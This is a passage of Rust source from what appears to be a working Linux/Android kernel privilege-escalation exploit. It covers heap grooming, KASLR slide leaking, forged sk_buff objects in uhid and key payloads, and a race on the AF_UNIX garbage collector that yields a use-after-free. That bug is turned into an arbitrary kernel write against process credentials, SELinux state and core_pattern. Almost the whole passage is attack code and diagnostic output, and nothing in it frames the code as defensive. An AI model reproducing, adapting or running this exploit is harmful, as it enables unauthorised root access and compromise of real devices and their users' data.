            "--target" => target_name = args[i + 1].clone(),
            "--uaf" => uaf_probe = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--keyhost" => keyhost = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--skbhost" => skbhost = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--hidleak" => hidleak = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--wtarg" => wtarg_name = args[i + 1].clone(),
            "--faddr" => faddr_override = u64::from_str_radix(args[i + 1].trim_start_matches("0x"), 16).unwrap_or(0),
            "--pidfile" => pidfile = Some(args[i + 1].clone()),
            _ => {}
        }
        i += 1;
    }
    if let Some(p) = &pidfile {
        let _ = std::fs::write(p, format!("{}\n", std::process::id()));
    }
    // All kmalloc-16k activity must stay on one CPU: pin first, burn the
    // per-cpu slab with the 4096 carrier uhid_devices, and only then leak the
    // anchor so that the anchor device (whose input_buf holds the fake skb)
    // is the freshest 16 KB allocation on CPU0.  The bogus free during the
    // destructive read then hits CPU0's current slab and the very next
    // alloc (the UAF probe's open) can be handed the same address.
    pin_cpu(0);
    // Fast mode: no persistent carrier generation from startup.  Every gate
    // keeps its carriers alive for the rest of the process (see `leaked`),
    // so the kmalloc-256 hole pool stays at the system-only baseline and
    // the post-release spray always allocates fresh slabs.  This also
    // removes the per-attempt pre-arm/destroy churn that dominated the
    // wall clock.
    let mut carrier_fds: Vec<std::fs::File> = Vec::new();
    println!("[chain2] preopened carriers={}", carrier_fds.len());
    let want_page_trace = std::env::var("EK53361_PAGETRACE")
        .map(|v| v == "1" || v.eq_ignore_ascii_case("true"))
        .unwrap_or(false);
    let page_trace = want_page_trace && crate::traceleak::page_trace_enable();
    if !want_page_trace {
        // A previous diagnostic run leaves the page events enabled
        // globally; that flood changes allocation timing and fills the raw
        // pipes with unrelated records.
        crate::traceleak::trace_events_cleanup();
    }
    println!("[pagetrace] enable={page_trace}");
    // Pin the process's user pages so their faults cannot steal the freed
    // target page during the carrier spray.  Raise the memlock limit to its
    // hard maximum first; the shell default is too small for mlockall.
    let (gr, sr, mlock_rc) = unsafe {
        #[repr(C)]
        struct RLimit {
            cur: u64,
            max: u64,
        }
        extern "C" {
            fn getrlimit(resource: i32, rlim: *mut RLimit) -> i32;
            fn setrlimit(resource: i32, rlim: *const RLimit) -> i32;
            fn mlockall(flags: i32) -> i32;
        }
        let mut rl = RLimit { cur: 0, max: 0 };
        let gr = getrlimit(8 /* RLIMIT_MEMLOCK */, &mut rl);
        let sr = if gr == 0 {
            let want = RLimit {
                cur: rl.max,
                max: rl.max,
            };
            setrlimit(8, &want)
        } else {
            -1
        };
        let mr = mlockall(1 | 2); // MCL_CURRENT | MCL_FUTURE
        (gr, sr, mr)
    };
    println!("[pagetrace] rlimit gr={gr} sr={sr} mlockall={mlock_rc}");
    let mut page_left = 3usize;
    let mut anchor = match leak_anchor() {
        Some(a) => a,
        None => {
            println!("[chain2] uhid anchor leak failed");
            return;
        }
    };
    let slide = anchor.slide;
    // Publish the boot's KASLR slide for the post/KSU stage: the manager LKM
    // must be re-patched for this boot before the root child loads it, and
    // the post/KSU stage needs the same slide for the LKM rewrite.
    let _ = std::fs::write(
        "/data/local/tmp/ek53361_slide",
        format!("0x{slide:x}\n"),
    );
    println!("EK53361_SLIDE=0x{slide:x}");
    let mut cred_token: Option<String> = None;
    let mut cred_cpid: i32 = 0;
    if safegate {
        crate::traceleak::ensure_tracing_on();
    }
    let prof = *crate::profile::get();
    let target_link = match target_name.as_str() {
        "selinux" => prof.selinux_link,
        "coremode" => prof.target_link,
        other => match u64::from_str_radix(other.trim_start_matches("0x"), 16) {
            Ok(v) => v,
            Err(_) => {
                println!("[chain2] bad --target {other}");
                return;
            }
        },
    };
    let target = target_link.wrapping_add(slide);
    // Leak-only mode: fork+exec a child and publish its cred address to
    // /data/local/tmp/credinfo, no race and no go marker.  Later runs write
    // the individual cred fields through --wtarg credinfo:<off>.
    if wtarg_name == "credleak" {
        match crate::traceleak::leak_cred_exec(slide) {
            Some((cpid, p)) => println!(
                "[chain2] credleakonly child={cpid} cred=0x{p:x} token={}",
                std::process::id()
            ),
            None => println!("[chain2] credleakonly failed"),
        }
        return;
    }
    let delta = 0x100usize;
    // Key-payload host: the fake sk_buff lives at the start of a user-key
    // payload (kmalloc-8k, a real slab object) whose address is learned from
    // the raw kmalloc trace records.  next/prev cannot be self-pointers
    // (A is unknown at creation time), so they point at F, a known writable
    // spot inside the anchor's input_buf; __skb_unlink's two writes then land
    // harmlessly in that buffer while read_skb stays A.
    let mut wtarget: u64 = match wtarg_name.as_str() {
        "" | "cred8" | "cred38" | "cred8e" => 0,
        _ if wtarg_name.starts_with("credchild:") => 0,
        "corestr" => LINKED_CORE_PATTERN.wrapping_add(slide),
        other => u64::from_str_radix(other.trim_start_matches("0x"), 16).unwrap_or(0),
    };
    // The credleak stage stores a fourth field: a 4G-aligned direct-map
    // address bracketed by two live slab allocations of that child.  The
    // single-field cred write uses it as F so the store lands in a present
    // RAM page instead of an unmapped/RO 4G window base.
    let mut cred_faddr: u64 = 0;
    if let Some(off_str) = wtarg_name.strip_prefix("credinfo:") {
        let mut parts = off_str.split(',');
        let off = u64::from_str_radix(
            parts.next().unwrap_or("0").trim_start_matches("0x"),
            16,
        )
        .unwrap_or(0);
        let f_off = parts.next().map(|s| {
            u64::from_str_radix(s.trim_start_matches("0x"), 16).unwrap_or(0)
        });
        match std::fs::read_to_string("/data/local/tmp/credinfo") {
            Ok(t) => {
                let mut it = t.split_whitespace();
                let tok = it.next().unwrap_or("").to_string();
                let cpid: i32 = it.next().unwrap_or("0").parse().unwrap_or(0);
                let caddr = u64::from_str_radix(it.next().unwrap_or("0"), 16).unwrap_or(0);
                cred_faddr = it
                    .next()
                    .and_then(|s| u64::from_str_radix(s.trim_start_matches("0x"), 16).ok())
                    .unwrap_or(0);
                if caddr == 0 || unsafe { kill(cpid, 0) } != 0 {
                    println!("[chain2] credinfo invalid or child gone (pid={cpid})");
                    return;
                }
                cred_token = Some(tok);
                wtarget = caddr.wrapping_add(off);
                if let Some(fo) = f_off {
                    faddr_cred = caddr.wrapping_add(fo);
                    println!(
                        "[chain2] credinfo cred=0x{caddr:x} off=0x{off:x} T=0x{wtarget:x} \
                         paired F=0x{faddr_cred:x} (fo=0x{fo:x})"
                    );
                } else {
                    // Single-field hit: __skb_unlink rewrites *(T)=F, so the
                    // low 32 bits of F become the target field (securebits
                    // must end up zero).  F must therefore be 4G-aligned AND
                    // a mapped writable linear-map page.  The cred's own
                    // window base is not safe (it can sit below the RAM bank
                    // or on the RO kernel-image alias), so use the boundary
                    // bracketed by the child's live slab allocations instead;
                    // fall back to the uhid anchor's window, which is also a
                    // live kmalloc page.
                    if faddr_override == 0 {
                        if cred_faddr != 0 {
                            faddr_override = cred_faddr;
                            println!("[chain2] credinfo bracketed F=0x{faddr_override:x}");
                        } else {
                            faddr_override = anchor.uhid & 0xffff_ffff_0000_0000;
                            println!("[chain2] credinfo anchor-window F=0x{faddr_override:x}");
                        }
                    }
                    println!("[chain2] credinfo cred=0x{caddr:x} off=0x{off:x} T=0x{wtarget:x}");
                }
            }
            Err(_) => {
                println!("[chain2] credinfo missing");
                return;
            }
        }
    }
    if let Some(off_str) = wtarg_name.strip_prefix("credchild:") {
        let off = u64::from_str_radix(off_str.trim_start_matches("0x"), 16).unwrap_or(0);
        match crate::traceleak::leak_cred_exec(slide) {
            Some((cpid, p)) => {
                cred_cpid = cpid;
                cred_token = Some(format!("{}", std::process::id()));
                wtarget = p.wrapping_add(off);
                println!("[chain2] credchild child={cpid} cred=0x{p:x} off=0x{off:x} T=0x{wtarget:x}");
            }
            None => {
                println!("[chain2] credchild leak failed");
                return;
            }
        }
    }
    if wtarg_name == "cred8e" {
        let _ = std::fs::remove_file("/data/local/tmp/credchild_go");
        let _ = std::fs::remove_file("/data/local/tmp/credchild.txt");
        match crate::traceleak::leak_cred_exec(slide) {
            Some((cpid, p)) => {
                cred_token = Some(format!("{}", std::process::id()));
                println!("[chain2] credleak_exec child={cpid} cred=0x{p:x}");
                wtarget = p.wrapping_add(8);
            }
            None => {
                println!("[chain2] credleak_exec failed");
                return;
            }
        }
    } else if wtarg_name.starts_with("cred") && !wtarg_name.starts_with("credinfo:") && !wtarg_name.starts_with("credchild:") {
        match crate::traceleak::leak_cred(slide) {
            Some((p, site)) => {
                println!("[chain2] credleak ptr=0x{p:x} site=0x{site:x}");
                wtarget = p.wrapping_add(if wtarg_name == "cred38" { 0x38 } else { 8 });
            }
            None => {
                println!("[chain2] credleak failed");
                return;
            }
        }
    }
    if wtarget != 0 {
        println!("[chain2] arbitrary-write target T=0x{wtarget:x} (next=T-8, prev=F)");
    }
    let mut hid_fd: Option<std::fs::File> = None;
    let mut hid_ev: Vec<u8> = Vec::new();
    let mut key_serial: Option<i64> = None;
    let mut skb_sv: Option<[i32; 2]> = None;
    let mut skb_site: u64 = 0;
    let a;
    if keyhost {
        let f = if faddr_cred != 0 {
            faddr_cred
        } else if faddr_override != 0 {
            faddr_override
        } else {
            anchor.uhid.wrapping_add(0x200)
        };
        let mut data = vec![0u8; 0x1FE8];
        put64(&mut data, 0x00, f); // next
        put64(&mut data, 0x08, f); // prev
        put32(&mut data, 0x44, 1); // UNIXCB.consumed == len
        put64(&mut data, 0x58, 1); // _skb_refdst odd
        put32(&mut data, 0x70, 1); // len
        put32(&mut data, 0x74, 0xFFFF_FFFF); // data_len wraps headlen to 2
        data[0x7e] = 1; // cloned
        put64(&mut data, prof.skb_head_off as usize, target.wrapping_sub(0x20)); // head (readable shinfo)
        // Decrement mode needs users=1 so consume_skb() runs skb_release_data
        // and touches the dataref at target.  The arbitrary-write mode does
        // its write in __skb_unlink() before consume_skb(); users=2 keeps
        // consume_skb() from freeing this host buffer, which the DGRAM
        // socket still owns (otherwise close() double-frees it and panics).
        put32(&mut data, prof.skb_users_off as usize, if wtarget != 0 { 2 } else { 1 }); // users
        match crate::traceleak::find_payload(&data, "ek53361-keyhost") {
            Some((serial, p)) => {
                key_serial = Some(serial);
                a = p.wrapping_add(0x18);
                println!(
                    "[chain2] keyhost serial={serial} payload=0x{p:x} A=0x{a:x} F=0x{f:x}"
                );
            }
            None => {
                println!("[chain2] keyhost trace leak failed");
                return;
            }
        }
    } else if skbhost {
        // Skb-head host: the fake sk_buff sits at object offset 0 of a real
        // kmalloc-8k skb head (AF_UNIX DGRAM, 0x1C00 data bytes + 0x180
        // shinfo).  A is the allocation's base, so consume_skb(A) frees a
        // well-formed slab object instead of an interior pointer.
        let f = if faddr_cred != 0 {
            faddr_cred
        } else if faddr_override != 0 {
            faddr_override
        } else {
            anchor.uhid.wrapping_add(0x200)
        };
        let mut data = vec![0u8; 0x1C00];
        if wtarget != 0 {
            // __skb_unlink: *(next+8) = prev and *(prev) = next.
            // next = T-8, prev = F  =>  *(T) = F, *(F) = T-8.
            put64(&mut data, 0x00, wtarget.wrapping_sub(8)); // next
            put64(&mut data, 0x08, f); // prev
        } else {
            put64(&mut data, 0x00, f); // next
            put64(&mut data, 0x08, f); // prev
        }
        put32(&mut data, 0x44, 1); // consumed == len
        put64(&mut data, 0x58, 1); // _skb_refdst odd
        put32(&mut data, 0x70, 1); // len
        data[0x7e] = 1; // cloned
        put64(&mut data, prof.skb_head_off as usize, target.wrapping_sub(0x20)); // head
        // See the keyhost comment: arbitrary writes do not need the consume
        // release, and users=2 avoids a double-owned kmalloc-8k host.
        put32(&mut data, prof.skb_users_off as usize, if wtarget != 0 { 2 } else { 1 }); // users
        let mut sv = [0i32; 2];
        if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
            println!("[chain2] skbhost socketpair failed");
            return;
        }
        let skb_site_link = if prof.skbdata_link != 0 {
            prof.skbdata_link.wrapping_add(slide)
        } else {
            0
        };
        match crate::traceleak::find_skb_head(&sv, &data, skb_site_link) {
            Some((p, site)) => {
                skb_sv = Some(sv);
                skb_site = site;
                a = p;
                println!("[chain2] skbhost head=0x{p:x} site=0x{site:x} F=0x{f:x} target=0x{target:x}");
                uafmark("skbhost_host_found");
                trace_off_sync();
                uafmark("trace_off_1");
            }
            None => {
                println!("[chain2] skbhost trace leak failed");
                return;
            }
        }
    } else {
        a = anchor.uhid + prof.uhid_input_data_off + delta as u64;
        println!(
            "[chain2] slide=0x{slide:x} uhid=0x{:x} fake2=0x{a:x} target({target_name})=0x{target:x}",
            anchor.uhid
        );
        let fake = build_fake2(a, target);
        if !send_fake2(&mut anchor.a, &fake, delta) {
            println!("[chain2] uhid input write failed");
            return;
        }
    }
    // UAF stage preparation: the forged 16 KB uhid_device image and the
    // datagram socketpairs are built before the race so that, immediately
    // after the destructive read frees the page, only the send() calls are
    // needed to reclaim it.
    let forge = build_forge(anchor.uhid);
    let mut uaf_socks: Vec<[i32; 2]> = Vec::new();
    if uaf_probe {
        for _ in 0..64 {
            let mut sv = [0i32; 2];
            if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
                break;
            }
            uaf_socks.push(sv);
        }
        println!("[uaf] prepared dgram pairs={}", uaf_socks.len());
    }
    let mut skb_reclaim_socks: Vec<[i32; 2]> = Vec::new();
    if skbhost {
        for _ in 0..16 {
            let mut sv = [0i32; 2];
            if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
                break;
            }
            skb_reclaim_socks.push(sv);
        }
        println!("[skbhost] reclaim socketpairs={}", skb_reclaim_socks.len());
    }
    if hidleak {
        const DESC2: [u8; 50] = [
            0x05, 0x01, 0x09, 0x02, 0xA1, 0x01, 0x09, 0x01, 0xA1, 0x00, 0x05, 0x09,
            0x19, 0x01, 0x29, 0x03, 0x15, 0x00, 0x25, 0x01, 0x95, 0x03, 0x75, 0x01,
            0x81, 0x02, 0x95, 0x01, 0x75, 0x05, 0x81, 0x01, 0x05, 0x01, 0x09, 0x30,
            0x09, 0x31, 0x15, 0x81, 0x25, 0x7F, 0x75, 0x08, 0x95, 0x02, 0x81, 0x06,
            0xC0, 0xC0,
        ];
        let mut c = vec![0u8; 4376];
        put32(&mut c, 0, 11);
        let name = b"ek53361-leak";
        c[4..4 + name.len()].copy_from_slice(name);
        put_u16(&mut c, 4 + 256, DESC2.len() as u16);
        put_u16(&mut c, 4 + 258, 0x03);
        put_u32(&mut c, 4 + 260, 0x046d);
        put_u32(&mut c, 4 + 264, 0xc077);
        c[4 + 276..4 + 276 + DESC2.len()].copy_from_slice(&DESC2);
        hid_ev = c;
        hid_fd = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .custom_flags(O_CLOEXEC | O_NONBLOCK)
            .open("/dev/uhid")
            .ok();
        println!("[hidleak] pre-opened uhid fd={}", hid_fd.is_some());
    }
    let mut key_socks: Vec<[i32; 2]> = Vec::new();
    if keyhost {
        for _ in 0..128 {
            let mut sv = [0i32; 2];
            if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
                break;
            }
            key_socks.push(sv);
        }
        println!("[keyhost] reclaim socketpairs={}", key_socks.len());
    }
    let pattern = tile(a, target);
    // fake #1 as a 249-byte uhid rd_data blob (kmalloc-256).  The blob
    // starts at the object base, so its first 249 bytes are the fake.
    let mut blob1 = vec![0u8; 249];
    blob1.copy_from_slice(&pattern[..249]);
    if safegate {
        // Shape the tile so the actor copy ALWAYS takes the header path:
        //   copy = (len - data_len) - consumed  (u32)
        // With len=1, data_len=0xffffffff the subtraction wraps to 2, so
        // copy > 0 and the zero-length iovec makes short_copy return 0
        // (iov_iter_count == 0) without ever reading skb_shinfo().  A
        // len/data_len pair that made copy <= 0 would fall through to
        // skb_shinfo(skb)->nr_frags; with head=end=0 that is a NULL
        // dereference and a guaranteed oops.
        put32(&mut blob1, 0x70, 1);
        put32(&mut blob1, 0x74, 0xFFFF_FFFF);
        put64(&mut blob1, prof.skb_head_off as usize, target.wrapping_sub(0x20));
    }
    // The uhid rd_data is read from this user buffer on every carrier arm;
    // lock it explicitly so those faults cannot take the freed page.
    let mlock_blob = unsafe {
        extern "C" {
            fn mlock(addr: *const c_void, len: usize) -> i32;
        }
        mlock(blob1.as_ptr() as *const c_void, blob1.len())
    };
    println!("[pagetrace] mlock_blob={mlock_blob}");

    let mut rng: u64 = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x9e3779b97f4a7c15);
    let mut next = || {
        rng ^= rng << 13;
        rng ^= rng >> 7;
        rng ^= rng << 17;
        rng
    };
    // Diagnostics for the high-failure-rate investigation: distinguish the
    // GC purge from the safe-gate carrier reclaim.
    let mut purged_count = 0usize;
    let mut gate_true_count = 0usize;
    let mut gate_false_count = 0usize;
    let mut inpage_max = 0usize;
    // Diagnostic: do the post-release carrier allocations land in fresh,
    // densely packed slabs, or are they absorbed by partially filled slabs
    // left over from earlier attempts (foreign objects keeping them partial)?
    let mut block_seen: std::collections::HashSet<u64> = std::collections::HashSet::new();
    // Carrier generations that stay allocated for the rest of the process:
    // freeing any of them refills the kmalloc-256 hole pool, and the next
    // gate's post-release spray would be absorbed instead of allocating the
    // fresh slabs that must claim the released target page.
    let mut leaked: Vec<Vec<std::fs::File>> = Vec::new();
    // The hole-pool burn is a process-lifetime resource: once the pool has
    // been filled (key payloads, or the uhid pre-arm where those are denied)
    // it must stay filled across attempts.  Rebuilding it per attempt both
    // pays 2048 uhid create/destroy cycles and refills the pool on every
    // miss, which is what made the no-KSU accepting opening slow.
    let mut burn_done = false;
    let mut burn_gen: Option<Vec<std::fs::File>> = None;
    let mut burn_kind = "none";

    for a_i in 1..=attempts {
        // Build the whole sandwich/chain on one CPU so every skb of the
        // window comes from that CPU's per-cpu slab; foreign skb traffic on
        // other CPUs then cannot insert objects into the OOB skb's slab.
        pin_cpu(0);
        let kw = 2_000 + next() % 8_000;
        // Long-gc bias: purges cluster in the top buckets (35-40 ms had the
        // most purges per unit range; every confirmed gate used gc >=
        // 22.9 ms), and under the current background load the GC kworker can
        // run later than 40 ms.  Cover 30-55 ms so the peek still lands
        // after a delayed purge.
        let gc = 30_000 + next() % 25_000;
        let mut prep = match prepare(true, safegate) {
            Some(p) => p,
            None => {
                println!("[chain2] prepare failed");
                println!(
                    "[chain2] summary attempts={a_i} purged={purged_count} gate_true={gate_true_count} gate_false={gate_false_count} inpage_max={inpage_max}"
                );
                return;
            }
        };
        // PRE-RACE safegate prep: every buffer/allocation the release+spray
        // path needs is prepared here, before the target page exists.  After
        // the purge is observed only syscalls that free and allocate run.
        let mut sg_prep: Option<SafegatePrep> = None;
        if safegate {
            pin_cpu(0);
            let mut scratch = crate::traceleak::RawScratch::new(16, 1 << 20);
            let mut sink: Vec<crate::traceleak::RawRec> = Vec::new();
            crate::traceleak::prefault_recs(&mut sink, 1 << 16);
            let mut mine: Vec<u64> = Vec::new();
            crate::traceleak::prefault_u64(&mut mine, 8192);
            let mut chunk: Vec<crate::traceleak::RawRec> = Vec::new();
            crate::traceleak::prefault_recs(&mut chunk, 1 << 18);
            let mut evbuf = [0u8; 4376];
            evbuf.fill(0xFF);
            evbuf.fill(0);
            // Fast mode: burn the kmalloc-256 hole pool ONCE per process and
            // keep that generation alive for the rest of the run.  Burning
            // per attempt used to rebuild 2048 uhid carriers on every miss,
            // which refilled the very hole pool the next gate's spray has to
            // overcome and dominated the no-KSU (enforcing) wall clock.
            //
            // Burn vectors, in suitability order:
            //  - user-key payloads (datalen 232 -> 256 B, plain kmalloc):
            //    fast and free of device churn, but `add_key` is denied by
            //    SELinux while enforcing and needs a raised key quota
            //    (20000/200 by default) even when permissive.
            //  - tmpfs `user.*` xattrs: the previous candidate, but this
            //    kernel is built with CONFIG_TMPFS_XATTR=n, so fsetxattr on
            //    a memfd or /tmp file always returns EOPNOTSUPP.
            //  - uhid pre-arm (UHID_CREATE2 rd_data kmemdup): the only burn
            //    that works in the enforcing shell domain.  2048 is the
            //    smallest size that still beats the system's kmalloc-256
            //    hole pool there (1024 left full32=0: every spray object
            //    was absorbed and the gate could never see a fresh slab).
            if !burn_done {
                let k = burn_key_payloads(4096);
                if k >= 1024 {
                    burn_done = true;
                    burn_kind = "key";
                    println!("[chain2] hole burn={k} kind=key");
                }
            }
            if !burn_done && burn_gen.is_none() {
                let mut files = preopen_uhid(2048);
                let n = arm_uhid_into(&mut files, &blob1, &mut evbuf);
                burn_gen = Some(files);
                burn_done = true;
                burn_kind = "uhid";
                println!("[chain2] hole burn={n} kind=uhid");
            }
            let _ = burn_kind;
            let mut fresh = preopen_uhid(512);
            let split = 0usize;
            let armed = 0usize;
            // Socketpair for the post-release skb burst.  Created here so the
            // socket/file allocations do not happen inside the window.
            let mut bsv = [0i32; 2];
            let burst_sock = if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, bsv.as_mut_ptr()) } == 0 {
                Some(bsv)
            } else {
                None
            };
            // Pre-allocate the skbs for the free-based unfreeze.  They are
            // freed on the GC CPU after the release; the frees (not
            // allocations) overflow that CPU's skbuff cpu_partial list and
            // make SLUB discard the emptied OOB slab without a new_slab
            // allocation that could take the page first.
            if let Some(bs) = burst_sock {
                let byte = b'X';
                for _ in 0..512 {
                    unsafe {
                        let _ = send(
                            bs[1],
                            &byte as *const u8 as *const c_void,
                            1,
                            MSG_DONTWAIT | MSG_NOSIGNAL,
                        );
                    }
                }
            }
            let ken = crate::traceleak::enable_sys("kmem", "kmalloc");
            let _kw = crate::traceleak::enable_sys("skb", "kfree_skb");
            if ken {
                // Drain (consume) the ring without parsing records: the
                // parsed sink is only needed by the watch below, and parsing
                // ~8 MB of raw kmalloc events every attempt burns real CPU.
                crate::traceleak::drain_all_cpus_scratch(&mut scratch, 8 << 20);
            }
            sg_prep = Some(SafegatePrep {
                scr: scratch,
                sink,
                mine,
                chunk,
                evbuf,
                fresh,
                armed,
                split,
                ken,
                burst_sock,
            });
        }
        let (victim, purged) = race(&prep, kw, gc);
        if purged {
            purged_count += 1;
        }
        if victim < 0 || !purged {
            if victim >= 0 {
                unsafe {
                    close(victim);
                }
            }
            prep.cleanup();
            if let Some(st) = sg_prep.take() {
                let _ = crate::traceleak::force_disable_sys("kmem", "kmalloc");
                let _ = crate::traceleak::force_disable_sys("skb", "kfree_skb");
                if let Some(bs) = st.burst_sock {
                    unsafe {
                        close(bs[0]);
                        close(bs[1]);
                    }
                }
                drop(st.fresh);
            }
            if a_i % 5 == 0 {
                println!("[chain2] attempt {a_i} miss");
            }
            continue;
        }
        println!("[chain2] attempt {a_i} PURGED (kw={kw} gc={gc}) — reclaim");

        // exploit.cc waits 10 ms after the race for the GC kworker to finish
        // the hitlist purge; sync_unix_gc_lock only observes the lock release.
        // The safegate path instead watches the actual kfree_skb below.
        if !safegate {
            unsafe {
                let ts = Timespec {
                    sec: 0,
                    nsec: 10_000_000,
                };
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
        }
        // Pin first: the emptied OOB slab is discarded to this CPU's PCP
        // and the spray below takes it from the same CPU.
        pin_cpu(0);
        let mut fire = false;
        if safegate {
            let mut st = match sg_prep.take() {
                Some(s) => s,
                None => {
                    if victim >= 0 {
                        unsafe {
                            close(victim);
                        }
                    }
                    prep.cleanup();
                    continue;
                }
            };
            let s = prep.oob_addr;
            // Free the LAST two groom sockets BEFORE the watch.  Their skbs
            // are the ones allocated immediately before the sandwich and
            // they are not part of the OOB slab, which must stay FULL until
            // the GC frees the dangling skb.  Freeing them first also puts
            // the target page at the head of CPU0's PCP when it is
            // discarded by the close below.
            let mut b = [0u8; 1];
            for g in prep.groom.iter().rev().take(2) {
                for _ in 0..GROOM_SKBS {
                    unsafe {
                        let _ = recv(g[0], b.as_mut_ptr() as *mut c_void, 1, MSG_DONTWAIT);
                    }
                }
            }
            // Watch the GC's actual kfree_skb of the OOB skb.  Until that
            // happens the OOB slab is full, so no foreign skb can settle in
            // it; a fixed sleep (or freeing the sandwich first) instead
            // leaves free slots in the slab for milliseconds, and foreign
            // skbs take them, so the slab never empties.
            let watch = wait_kfree_skb(s, &mut st.scr, &mut st.sink, 50_000);
            let (watch_cpu, watch_ms) = match watch {
                Some(t) => t,
                None => {
                    let _ = crate::traceleak::force_disable_sys("skb", "kfree_skb");
                    let _ = crate::traceleak::force_disable_sys("kmem", "kmalloc");
                    if victim >= 0 {
                        unsafe {
                            close(victim);
                        }
                    }
                    prep.cleanup();
                    if let Some(bs) = st.burst_sock {
                        unsafe {
                            close(bs[0]);
                            close(bs[1]);
                        }
                    }
                    drop(st.fresh);
                    println!("[chain2] purge watch S=0x{s:x} timeout 50ms");
                    continue;
                }
            };
            // No syscall besides the close before the release: the dangling
            // slot is free from this moment on, and closing the sandwich
            // socket frees every remaining skb of the OOB slab, so the
            // emptied slab is discarded to CPU0's PCP right here.
            prep.free_sandwich();
            let me = std::process::id() as i32;
            let mut armed = st.armed;
            if st.ken {
                let total = st.fresh.len();
                let from = st.split;
                let mid = from + (total - from) / 2;
                // First on CPU0 (the close's frees ran here): if the slab
                // was not frozen elsewhere, its page is on this PCP and
                // taking it here immediately is what the successful gates
                // showed.  (Doing the GC CPU first measurably hurt: 0/18 vs
                // ~1/10 with this order.)
                armed += arm_range(&mut st, &blob1, me, from, mid);
                // Then on the CPU whose GC kworker freed S: SLUB may have
                // frozen the slab onto that CPU's partial list; the skb
                // drain flushes it and discards the emptied slab there.
                if watch_cpu != 0 {
                    pin_cpu(watch_cpu);
                }
                if let Some(bs) = st.burst_sock {
                    let mut fb = [0u8; 1];
                    for _ in 0..512 {
                        unsafe {
                            let _ = recv(
                                bs[0],
                                fb.as_mut_ptr() as *mut c_void,
                                1,
                                MSG_DONTWAIT,
                            );
                        }
                    }
                }
                armed += arm_range(&mut st, &blob1, me, mid, total);
            }
            let old_gen = std::mem::replace(&mut carrier_fds, st.fresh);
            let _ = crate::traceleak::force_disable_sys("skb", "kfree_skb");
            let _ = crate::traceleak::force_disable_sys("kmem", "kmalloc");
            if let Some(bs) = st.burst_sock {
                unsafe {
                    close(bs[0]);
                    close(bs[1]);
                }
            }
            println!("[chain2] purge watch S=0x{s:x} kfree_skb cpu={watch_cpu} +{watch_ms}ms");
            let mine = st.mine;
            // Keep the previous generation allocated instead of freeing it:
            // its frees would recreate the very hole pool the next gate's
            // spray has to overcome.  The fds live until this process exits.
            if !old_gen.is_empty() {
                leaked.push(old_gen);
            }
            // 4) S was learned in prepare() while the OOB skb was still live
            //    (probe_live_oob); the dangling slot is never probed.  The
            //    address is unchanged until the purge frees that very skb.
            let s = prep.oob_addr;
            uafmark("safe_s_known");
            // 5) Confirm: one of our kmalloc-256 blobs must sit exactly at S.
            let mut inpage = 0usize;
            let mut confirmed = false;
            if s != 0 {
                let page_base = s & !0x1FFFu64;
                inpage = mine.iter().filter(|p| (**p & !0x1FFFu64) == page_base).count();
                confirmed = mine.iter().any(|p| *p == s);
            }
            println!(
                "[chain2] safe gate S=0x{s:x} carriers={} armed={armed} seen={} inpage={inpage} confirmed={confirmed}",
                carrier_fds.len(),
                mine.len()
            );
            {
                let mut per_block: std::collections::HashMap<u64, usize> =
                    std::collections::HashMap::new();
                for p in &mine {
                    *per_block.entry(p & !0x1FFFu64).or_insert(0) += 1;
                }
                let blocks = per_block.len();
                let maxb = per_block.values().copied().max().unwrap_or(0);
                let full32 = per_block.values().filter(|c| **c >= 32).count();
                let fresh = per_block.keys().filter(|b| !block_seen.contains(b)).count();
                block_seen.extend(per_block.keys().copied());
                println!(
                    "[chain2] safe layout blocks={blocks} max_per_block={maxb} full32={full32} new_blocks={fresh}"
                );
            }
            inpage_max = inpage_max.max(inpage);
            if confirmed {
                gate_true_count += 1;
            } else {
                gate_false_count += 1;
            }
            if page_trace && page_left > 0 {
                page_left -= 1;
                let s_probe = prep.oob_addr;
                let s_page = s_probe & !0x1FFFu64;
                let mut krecs = Vec::new();
                crate::traceleak::read_all_cpus(&mut krecs);
                // Shape match on the freed pointer: the kfree event id is
                // kernel-specific, but p+16 is the same on every build.
                let kfree_exact = krecs
                    .iter()
                    .filter(|r| r.ptr == s_probe)
                    .count();
                let page_cpu = krecs
                    .iter()
                    .find(|r| (r.ptr & !0x1FFFu64) == s_page)
                    .map(|r| r.cpu);
                let kfree_page = krecs
                    .iter()
                    .filter(|r| (r.ptr & !0x1FFFu64) == s_page)
                    .count();
                let text =
                    crate::traceleak::read_trace_text_cpu_cap(page_cpu.unwrap_or(0), 8 << 20)
                        .unwrap_or_default();
                let mut free_pfns: Vec<u64> = Vec::new();
                for l in page_trace_lines(&text, None, false, 8) {
                    if let Some(p) = page_pfn(&l) {
                        free_pfns.push(p);
                    }
                }
                let mut same = 0usize;
                for l in page_trace_lines(&text, None, true, 20) {
                    if let Some(p) = page_pfn(&l) {
                        if free_pfns.contains(&p) {
                            same += 1;
                        }
                    }
                }
                println!(
                    "[pagetrace] S=0x{s_probe:x} page=0x{s_page:x} kfree_exact={kfree_exact} kfree_page={kfree_page} cpu={page_cpu:?} free_pfns={free_pfns:?} same_pfn={same}"
                );
                for l in page_trace_lines(&text, None, false, 8) {
                    println!("[pagetrace] free {l}");
                }
                for l in page_trace_lines(&text, None, true, 16) {
                    println!("[pagetrace] alloc {l}");
                }
            }
            uafmark("safe_gate_checked");
            if confirmed && !dry {
                let r = crate::traceleak::safe_oob_recv(victim, false);
                println!("[chain2] SAFE destructive recv ret={r} S=0x{s:x}");
                uafmark("safe_fired");
                fire = true;
            }
        } else {
            // Legacy release order (root shrink-watcher gate path).
            let mut b = [0u8; 1];
            for g in prep.groom.iter().take(2) {
                for _ in 0..GROOM_SKBS {
                    unsafe {
